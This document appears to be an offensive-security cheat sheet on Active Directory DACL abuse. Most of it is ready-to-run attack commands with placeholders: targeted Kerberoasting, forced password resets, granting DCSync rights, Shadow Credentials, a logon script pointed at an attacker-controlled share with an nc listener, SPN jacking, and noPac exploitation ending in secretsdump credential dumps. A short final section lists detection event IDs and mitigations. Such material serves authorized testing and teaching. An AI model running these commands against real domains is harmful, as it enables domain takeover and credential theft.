# AD ACL Abuse (DACL Attacks)

Active Directory Discretionary Access Control Lists (DACLs) define which principals can read or modify directory objects. Each entry in a DACL is an Access Control Entry (ACE). Misconfigured ACEs (`GenericAll`, `GenericWrite`, `WriteDACL`, `WriteOwner`, `ForceChangePassword`, `AddMember`, `WriteProperty`, `AllExtendedRights`) allow direct privilege escalation, credential theft, or lateral movement.

---

## 1. DACLs Overview & Enumeration

```text
AD Object (e.g., User: <TARGET_USER>)
└── DACL
    ├── ACE 1: DOMAIN ADMINS -> Full Control (GenericAll)
    ├── ACE 2: <USERNAME>    -> GenericWrite  (abusable edge)
    └── ACE 3: Everyone      -> Read
```

| Right | What It Allows | Canonical Abuse |
|---|---|---|
| `GenericAll` | Full control | Reset password, RBCD, Shadow Creds, DCSync |
| `GenericWrite` | Write non-protected attributes | Add SPN -> Targeted Kerberoast, Shadow Creds, RBCD |
| `WriteOwner` | Change object owner | Take ownership -> implicit `WriteDACL` -> `GenericAll` |
| `WriteDACL` | Modify the DACL itself | Grant yourself `GenericAll` or `DCSync` |
| `ForceChangePassword` | Reset password without knowing current | Direct account takeover |
| `AddMember` / `WriteProperty (member)` | Add users to a group | Add controlled account to privileged group |
| `WriteProperty (msDS-KeyCredentialLink)` | Add certificate key credential | Shadow Credentials (PKINIT -> NT hash) |
| `WriteProperty (servicePrincipalName)` | Set SPN on an account | Targeted Kerberoasting / SPN Jacking |
| `WriteProperty (scriptPath)` | Modify user logon script | Code execution on user logon |
| `GetChanges` + `GetChangesAll` | Directory replication | DCSync |

### Enumeration

```bash
# BloodyAD — list objects your account can modify (canonical check)
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' get writable --detail
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' get object '<TARGET_USER>' --attr ntSecurityDescriptor

# Impacket dacledit — read ACEs on user, computer, or domain object
impacket-dacledit -action read -target '<TARGET_USER>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-dacledit -action read -target-dn 'DC=<DOMAIN>,DC=<TLD>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-dacledit -action read -target '<TARGET_COMPUTER>$' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```powershell
# Check who owns an object & find ACLs assigned to a specific user/SID
Get-DomainObject -Identity '<TARGET_USER>' | Select-Object objectsid, ntsecuritydescriptor
Find-InterestingDomainAcl -ResolveGUIDs | Where-Object { $_.IdentityReferenceName -match '<USERNAME>|<GROUP>' }
Get-DomainObjectAcl -Identity '<TARGET_USER>' -ResolveGUIDs
Get-DomainObjectAcl -Identity 'DC=<DOMAIN>,DC=<TLD>' -ResolveGUIDs |
    Where-Object { $_.ActiveDirectoryRights -match 'WriteProperty|GenericAll|GenericWrite' }

$sid = (Get-DomainUser '<USERNAME>').objectsid
Get-DomainObjectAcl -ResolveGUIDs | Where-Object { $_.SecurityIdentifier -eq $sid }
```

> For visual graph discovery, see [BloodHound & SharpHound](bloodhound.md) and [BloodHound Cypher Queries](bloodhound-cypher.md#5-acl-abuse-queries). For computer write rights (`msDS-AllowedToActOnBehalfOfOtherIdentity`), see the complete RBCD walkthrough in [Resource-Based Constrained Delegation (RBCD)](delegation-rbcd.md).

---

## 2. Abusing DACLs

### 2.1 Targeted Kerberoasting

Requires `WriteProperty` (`servicePrincipalName`), `GenericWrite`, or `GenericAll` on a target user. Adding a temporary SPN makes any account (even without an existing SPN) Kerberoastable; remove the SPN afterward. See [Kerberoasting](kerberoasting.md).

```bash
# 1. Add temporary SPN with BloodyAD
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' servicePrincipalName -v 'fake/roast.<DOMAIN>'

# 2. Request TGS & crack
impacket-GetUserSPNs '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP> -request-user '<TARGET_USER>' -outputfile <KERBEROAST_OUTPUT>
hashcat -m 13100 <KERBEROAST_OUTPUT> <WORDLIST>

# 3. Cleanup SPN
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' servicePrincipalName -v ''
```

```powershell
# PowerView & Rubeus equivalent (verify WriteSPN right first)
Get-DomainObjectAcl -Identity '<TARGET_USER>' -ResolveGUIDs |
    Where-Object { $_.ActiveDirectoryRights -match 'WriteProperty|GenericWrite|GenericAll' -and $_.ObjectAceType -match 'servicePrincipalName' }
Set-DomainObject -Identity '<TARGET_USER>' -Set @{serviceprincipalname='fake/roast.<DOMAIN>'}
Rubeus.exe kerberoast /user:<TARGET_USER> /outfile:<KERBEROAST_OUTPUT> /nowrap
Set-DomainObject -Identity '<TARGET_USER>' -Clear serviceprincipalname
```

### 2.2 AddMembers

Requires `AddMember`, `WriteProperty (member)`, `GenericWrite`, or `GenericAll` on a group.

```bash
# BloodyAD / net rpc / Impacket
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' add groupMember '<TARGET_GROUP>' '<USERNAME>'
net rpc group addmem '<TARGET_GROUP>' '<USERNAME>' -U '<DOMAIN>/<USERNAME>%<PASSWORD>' -S <DC_IP>
addToGroupMember.py -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>' -group '<TARGET_GROUP>' -member '<USERNAME>'

# Refresh TGT to obtain updated group membership in PAC
impacket-getTGT '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP>
export KRB5CCNAME='<USERNAME>.ccache'
impacket-secretsdump -k -no-pass '<DOMAIN>/<USERNAME>@<DC_FQDN>'
```

```powershell
Add-DomainGroupMember -Identity '<TARGET_GROUP>' -Members '<USERNAME>'
Get-DomainGroupMember -Identity '<TARGET_GROUP>' | Select-Object MemberName
```

### 2.3 Password Abuse (`ForceChangePassword`)

Requires `ForceChangePassword` or `GenericAll` on a user. Directly resets the password without knowing the old one (noisy—locks out the real user; prefer Shadow Credentials when PKINIT is available).

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' set password '<TARGET_USER>' '<NEW_PASSWORD>'
net rpc password '<TARGET_USER>' '<NEW_PASSWORD>' -U '<DOMAIN>/<USERNAME>%<PASSWORD>' -S <DC_IP>
impacket-changepasswd '<DOMAIN>/<TARGET_USER>' -newpass '<NEW_PASSWORD>' -altuser '<USERNAME>' -altpass '<PASSWORD>' -dc-ip <DC_IP>

nxc smb <DC_IP> -u '<TARGET_USER>' -p '<NEW_PASSWORD>'
```

```powershell
$NewPass = ConvertTo-SecureString '<NEW_PASSWORD>' -AsPlainText -Force
Set-DomainUserPassword -Identity '<TARGET_USER>' -AccountPassword $NewPass -Verbose
```

### 2.4 Granting Rights & Ownership (`WriteDACL` / `WriteOwner`)

```bash
# WriteDACL — grant FullControl on user or DCSync on domain object
impacket-dacledit -action write -rights FullControl -principal '<USERNAME>' -target '<TARGET_USER>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-dacledit -action write -rights DCSync -principal '<USERNAME>' -target-dn 'DC=<DOMAIN>,DC=<TLD>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'

# WriteOwner — take ownership first, then grant FullControl/DCSync
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' set owner '<TARGET_USER>' '<USERNAME>'
```

```powershell
# PowerView: WriteOwner -> WriteDACL -> WriteMembers / GenericAll / DCSync
Set-DomainObjectOwner -Identity '<TARGET_USER>' -OwnerIdentity '<USERNAME>'
Add-DomainObjectAcl -TargetIdentity '<TARGET_USER>' -PrincipalIdentity '<USERNAME>' -Rights All
Add-DomainObjectAcl -TargetIdentity '<TARGET_GROUP>' -PrincipalIdentity '<USERNAME>' -Rights WriteMembers
Add-DomainObjectAcl -TargetIdentity 'DC=<DOMAIN>,DC=<TLD>' -PrincipalIdentity '<USERNAME>' -Rights DCSync
```

---

## 3. Attribute Modification

### 3.1 Shadow Credentials (`msDS-KeyCredentialLink`)

Requires `WriteProperty (msDS-KeyCredentialLink)`, `GenericWrite`, or `GenericAll` on a user or computer, plus Domain Functional Level >= 2016 or an ADCS CA supporting PKINIT. Adds a controlled keypair to authenticate via PKINIT and recover the TGT and NT hash without changing the victim's password.

```bash
# Enumerate ADCS / existing shadow credentials first
certipy find -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -dc-ip <DC_IP> -vulnerable -stdout
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<TARGET_USER>' --action list --dc-ip <DC_IP>

# Certipy all-in-one (adds key credential, gets TGT & NT hash, cleans up)
certipy shadow auto -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET_USER>' -dc-ip <DC_IP>

# Manual Certipy flow
certipy shadow add -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -account '<TARGET_USER>' -dc-ip <DC_IP>
certipy auth -pfx '<TARGET_USER>.pfx' -dc-ip <DC_IP>
export KRB5CCNAME='<TARGET_USER>.ccache'
nxc smb <TARGET_IP> -u '<TARGET_USER>' -H '<NT_HASH>'

# pywhisker + PKINITtools alternative
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<TARGET_USER>' --action list --dc-ip <DC_IP>
python3 pywhisker.py -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' --target '<TARGET_USER>' --action add --dc-ip <DC_IP>
python3 gettgtpkinit.py -cert-pfx '<TARGET_USER>.pfx' '<DOMAIN>/<TARGET_USER>' '<TARGET_USER>.ccache'
python3 getnthash.py -key '<AS_REP_KEY>' '<DOMAIN>/<TARGET_USER>'

# Shadow Credentials on a DC computer account -> S4U2Self -> DCSync
certipy shadow auto -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -account '<DC_NAME>$' -dc-ip <DC_IP>
impacket-getST -spn 'cifs/<DC_FQDN>' -impersonate Administrator -dc-ip <DC_IP> -hashes ':<DC_NT_HASH>' '<DOMAIN>/<DC_NAME>$'
KRB5CCNAME='Administrator@cifs_<DC_FQDN>.ccache' impacket-secretsdump -k -no-pass '<DC_FQDN>'
```

```cmd
:: Windows — Whisker.exe + Rubeus.exe
Whisker.exe list /target:<TARGET_USER>
Whisker.exe add /target:<TARGET_USER> /domain:<DOMAIN> /dc:<DC_FQDN> /path:cert.pfx /password:<PFX_PASS>
Rubeus.exe asktgt /user:<TARGET_USER> /certificate:cert.pfx /password:<PFX_PASS> /ptt
Whisker.exe remove /target:<TARGET_USER> /domain:<DOMAIN> /dc:<DC_FQDN> /remove:<DEVICE_ID_GUID>
```

### 3.2 Logon Scripts (`scriptPath`)

Requires `WriteProperty (scriptPath)`, `GenericWrite`, or `GenericAll` on a user. Points the victim's logon script to an attacker-controlled UNC share so it executes in the victim's context on next logon.

```bash
# Host payload share / listener and update scriptPath
impacket-smbserver share /tmp/scripts -smb2support
python3 -m http.server 8080
nc -lvnp 4444
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  set object '<TARGET_USER>' scriptPath -v '\\<ATTACKER_IP>\share\<SCRIPT>.bat'

# Trigger/capture UNC auth or update SYSVOL domain logon scripts (requires DA / SYSVOL write)
sudo responder -I <INTERFACE> -dwv
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'gpupdate /force'
impacket-smbclient -k -no-pass '//<DC_FQDN>/SYSVOL'
```

```powershell
# PowerView / AD Module
Set-DomainObject -Identity '<TARGET_USER>' -Set @{scriptPath='\\<ATTACKER_IP>\share\<SCRIPT>.bat'}
Set-ADUser -Identity '<TARGET_USER>' -ScriptPath '\\<ATTACKER_IP>\share\<SCRIPT>.bat'
```

---

## 4. Spoofing

### 4.1 SPN Jacking

Combines Constrained Delegation (`KCD`) on `ServerA$` (allowed to delegate to `ServerB`) with `WriteSPN` on both `ServerB$` and the true target `ServerC$`: move `ServerB`'s SPN to `ServerC$`, request a delegated ticket via `ServerA$`, and rewrite the ticket SPN with `tgssub.py`.

```bash
# 1. Check KCD target SPNs on ServerA$
impacket-findDelegation -user '<SERVER_A>$' '<DOMAIN>/<USERNAME>:<PASSWORD>'

# 2. Clear SPN from ServerB$ and add it to ServerC$
addspn.py --clear -t '<SERVER_B>$' -u '<DOMAIN>/<USERNAME>' -p '<PASSWORD>' <DC_FQDN>
addspn.py -t '<SERVER_C>$' --spn 'cifs/<SERVER_B>' -u '<DOMAIN>/<USERNAME>' -p '<PASSWORD>' -c <DC_FQDN>

# 3. Request S4U ticket as Administrator via ServerA$
impacket-getST -spn 'cifs/<SERVER_B>' -impersonate Administrator '<DOMAIN>/<SERVER_A>$:<SERVER_A_PASS>'

# 4. Rewrite SPN in ticket to ServerC and authenticate
tgssub.py -in '<SERVER_B>.ccache' -out '<SERVER_C>.ccache' -altservice 'cifs/<SERVER_C>'
KRB5CCNAME='<SERVER_C>.ccache' impacket-secretsdump -k -no-pass '<SERVER_C_FQDN>'
```

### 4.2 `sAMAccountName` Spoofing (`noPac` — CVE-2021-42278 / CVE-2021-42287)

Exploits unpatched DCs (pre-Nov 2021 `KB5008102` / `KB5008380`) when `ms-DS-MachineAccountQuota >= 1` (default `10`). Any domain user creates a machine account, renames its `sAMAccountName` to match the DC without `$`, requests a TGT, renames it back, and uses `S4U2Self` to impersonate Domain Admin on the DC.

```bash
# Check MAQ and vulnerability status
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M maq
python3 scanner.py '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP> -use-ldap

# Automated exploit (noPac.py / sam_the_admin.py)
python3 noPac.py '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP> -dc-host '<DC_NAME>' --impersonate administrator -shell
python3 noPac.py '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP> -dc-host '<DC_NAME>' --impersonate administrator -dump -just-dc-user '<DOMAIN>/administrator'
python3 sam_the_admin.py '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP> -shell

# Manual 6-step workflow
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<COMPUTER_PASS>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
renameMachine.py -current-name '<FAKE_COMPUTER>$' -new-name '<DC_NAME>' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-getTGT '<DOMAIN>/<DC_NAME>:<COMPUTER_PASS>' -dc-ip <DC_IP>
export KRB5CCNAME='<DC_NAME>.ccache'
renameMachine.py -current-name '<DC_NAME>' -new-name '<FAKE_COMPUTER>$' -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-getST -spn 'cifs/<DC_FQDN>' -impersonate Administrator -dc-ip <DC_IP> -k -no-pass '<DOMAIN>/<DC_NAME>'
KRB5CCNAME='Administrator@cifs_<DC_FQDN>.ccache' impacket-secretsdump -k -no-pass '<DC_FQDN>'
```

---

## 5. Group Policy (GPO) Attacks

Write permissions (`GenericAll`, `GenericWrite`, `WriteProperty`, `WriteDACL`, `WriteOwner`) on a GPO linked to an OU allow pushing local admin additions, scheduled tasks, startup scripts, or user rights to every computer/user in that OU on GPO refresh (~90 minutes, or forced via `gpupdate /force`).

> For the full GPO enumeration, manual XML/`GPT.INI` `versionNumber` editing, GPO creation/ACL escalation, and detection walkthrough, see [GPO Abuse](gpo-abuse.md).

```powershell
# Find writable GPOs & linked OUs (PowerView)
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {
    $_.ActiveDirectoryRights -match 'WriteProperty|GenericWrite|GenericAll' -and
    $_.SecurityIdentifier -eq (Get-DomainUser '<USERNAME>').objectsid
}
Get-DomainGPOLinkedObject -GPOIdentity '<GPO_NAME_OR_GUID>'
Get-DomainGPO -Identity 'Default Domain Policy' | Select-Object DisplayName, Name
```

```cmd
:: SharpGPOAbuse.exe (Windows) — Local Admin, Scheduled Task, Startup Script, User Rights
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount '<USERNAME>' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddComputerTask --TaskName 'WindowsUpdate' --Author 'NT AUTHORITY\SYSTEM' --Command 'cmd.exe' --Arguments '<COMMAND_ARGS>' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddUserTask --TaskName 'ChromeUpdate' --Author '<DOMAIN>\<TARGET_USER>' --Command 'cmd.exe' --Arguments '<COMMAND_ARGS>' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddUserScript --ScriptName 'startup.bat' --ScriptContents '<SCRIPT_CMD>' --GPOName '<GPO_NAME>'
.\SharpGPOAbuse.exe --AddUserRights --UserRights 'SeTakeOwnershipPrivilege,SeRemoteInteractiveLogonRight' --UserAccount '<USERNAME>' --GPOName '<GPO_NAME>'
```

```bash
# pyGPOAbuse (Linux) & force GPO refresh
python3 pygpoabuse.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -dc-ip <DC_IP> -gpo-id '<GPO_GUID>' -type localadmin -user '<USERNAME>'
python3 pygpoabuse.py -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' -dc-ip <DC_IP> -gpo-id '<GPO_GUID>' -type task -command 'cmd.exe' -arguments '<COMMAND_ARGS>'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -M gpupdate
```

---

## 6. Detection, Mitigation & Cheat Sheet

### Key Event IDs

| Event ID | Meaning | Triggered By |
|---|---|---|
| `5136` | Directory Service object modified | ACLs, SPNs, `scriptPath`, `msDS-KeyCredentialLink`, GPO changes |
| `4662` | AD object operation performed | DCSync, extended rights |
| `4738` | User account changed | `scriptPath`, `SIDHistory`, UAC flags |
| `4741` / `4742` | Computer account created / changed | Machine account creation and `sAMAccountName` rename (`noPac`) |
| `4728` / `4756` | Member added to security group | `AddMember` abuse |
| `4768` / `4769` | Kerberos TGT / TGS requested | Shadow Credentials PKINIT (`4768`), Kerberoasting / SPN Jacking (`4769`) |
| `4698` / `4703` | Scheduled task created / Token privilege enabled | GPO scheduled task abuse / `SeDebugPrivilege` |

### Hardening & Mitigations

- Enable **Audit Directory Service Changes** (`5136`, `4662`), place privileged accounts in **Protected Users**, enforce Tier 0 separation, and audit ACLs/GPO permissions regularly with BloodHound.
- Patch `KB5008102` and set `ms-DS-MachineAccountQuota = 0` to block `noPac` and default RBCD machine creation.
- Monitor `msDS-KeyCredentialLink`, `scriptPath`, and `servicePrincipalName` changes; use gMSA accounts with AES-only encryption.

### Scenario Matrix

| Attack | Required Right | Target Object | Key Tools |
|---|---|---|---|
| **Targeted Kerberoasting** | `WriteProperty (SPN)` / `GenericWrite` | User | `bloodyAD`, `impacket-GetUserSPNs`, `Rubeus` |
| **AddMembers** | `AddMember` / `GenericWrite` | Group | `bloodyAD`, PowerView, `addToGroupMember.py` |
| **Password Abuse** | `ForceChangePassword` / `GenericAll` | User | `bloodyAD`, `impacket-changepasswd`, `net rpc` |
| **Grant DCSync / Ownership** | `WriteDACL` / `WriteOwner` | Domain / Any | `impacket-dacledit`, `bloodyAD`, PowerView |
| **RBCD** | Write `msDS-AllowedToActOnBehalfOfOtherIdentity` | Computer | [Delegation (RBCD)](delegation-rbcd.md), `bloodyAD` |
| **Shadow Credentials** | `WriteProperty (msDS-KeyCredentialLink)` | User / Computer | `certipy`, `pywhisker`, `Whisker.exe` |
| **Logon Script** | `WriteProperty (scriptPath)` | User | `bloodyAD`, PowerView, `Set-ADUser` |
| **SPN Jacking** | `WriteSPN` on 2 computers + KCD source | Computer | `addspn.py`, `impacket-getST`, `tgssub.py` |
| **`noPac` Spoofing** | Any domain user + `MAQ > 0` | Domain (unpatched) | `noPac.py`, `sam_the_admin.py` |
| **GPO Abuse** | `GenericWrite` on GPO | GPO | `SharpGPOAbuse.exe`, `pygpoabuse.py` |
